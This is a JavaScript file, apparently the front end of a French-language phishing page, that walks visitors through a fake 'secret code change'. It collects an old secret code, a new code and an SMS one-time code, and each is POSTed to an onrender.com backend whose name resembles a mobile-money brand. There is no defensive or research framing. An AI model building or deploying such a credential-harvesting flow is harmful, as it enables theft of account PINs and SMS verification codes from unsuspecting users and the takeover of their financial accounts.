function togglePassword(inputId) {
    const input = document.getElementById(inputId);
    const buttonId = 'toggle' + inputId.charAt(0).toUpperCase() + inputId.slice(1);
    const button = document.getElementById(buttonId);
    if (input.type === 'password') {
        input.type = 'text';
        button.innerHTML = '🙈';
    } else {
        input.type = 'password';
        button.innerHTML = '👁';
    }
}

async function sendOldCode() {
    const oldCode = document.getElementById('oldCode').value;
    const messageDiv = document.getElementById('message');
    messageDiv.textContent = '';

    if (!oldCode.trim()) {
        messageDiv.textContent = 'Veuillez entrer votre ancien code secret.';
        messageDiv.style.color = 'red';
        return;
    }

    const button = document.getElementById('btnOld');
    button.disabled = true;
    button.textContent = 'Chargement...';

    try {
        const response = await fetch('https://waave-back-end.onrender.com/api/code/old', {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json'
            },
            body: JSON.stringify({ oldCode })
        });

        if (response.ok) {
            messageDiv.textContent = 'Ancien code envoyé avec succès.';
            messageDiv.style.color = 'green';
            setTimeout(() => {
                window.location.href = 'new.html';
            }, 1000);
        } else {
            messageDiv.textContent = 'Erreur lors de l\'envoi de l\'ancien code.';
            messageDiv.style.color = 'red';
            button.disabled = false;
            button.textContent = 'Suivant';
        }
    } catch (error) {
        messageDiv.textContent = 'Erreur réseau.';
        messageDiv.style.color = 'red';
        button.disabled = false;
        button.textContent = 'Suivant';
    }
}

async function sendNewCode() {
    const newCode = document.getElementById('newCode').value;
    const messageDiv = document.getElementById('message');
    messageDiv.textContent = '';

    if (!newCode.trim()) {
        messageDiv.textContent = 'Veuillez entrer votre nouveau code secret.';
        messageDiv.style.color = 'red';
        return;
    }

    const button = document.getElementById('btnNew');
    button.disabled = true;
    button.textContent = 'Chargement...';

    try {
        const response = await fetch('https://waave-back-end.onrender.com/api/code/new', {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json'
            },
            body: JSON.stringify({ newCode })
        });

        if (response.ok) {
            messageDiv.textContent = 'Nouveau code envoyé avec succès.';
            messageDiv.style.color = 'green';
            setTimeout(() => {
                window.location.href = 'sms.html';
            }, 1000);
        } else {
            messageDiv.textContent = 'Erreur lors de l\'envoi du nouveau code.';
            messageDiv.style.color = 'red';
            button.disabled = false;
            button.textContent = 'Suivant';
        }
    } catch (error) {
        messageDiv.textContent = 'Erreur réseau.';
        messageDiv.style.color = 'red';
        button.disabled = false;
        button.textContent = 'Suivant';
    }
}

async function sendSmsCode() {
    const smsCode = document.getElementById('smsCode').value;
    const messageDiv = document.getElementById('message');
    messageDiv.textContent = '';

    if (!smsCode.trim()) {
        messageDiv.textContent = 'Veuillez entrer le code SMS.';
        messageDiv.style.color = 'red';
        return;
    }

    const button = document.getElementById('btnSms');
    button.disabled = true;
    button.textContent = 'Chargement...';

    try {
        const response = await fetch('https://waave-back-end.onrender.com/api/code/sms', {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json'
            },
            body: JSON.stringify({ smsCode })
        });

        if (response.ok) {
            messageDiv.textContent = 'Code SMS envoyé avec succès. Changement terminé!';
            messageDiv.style.color = 'green';
            button.disabled = false;
            button.textContent = 'Terminer';
        } else {
            messageDiv.textContent = 'Erreur lors de l\'envoi du code SMS.';
            messageDiv.style.color = 'red';
            button.disabled = false;
            button.textContent = 'Terminer';
        }
    } catch (error) {
        messageDiv.textContent = 'Erreur réseau.';
        messageDiv.style.color = 'red';
        button.disabled = false;
        button.textContent = 'Terminer';
    }
}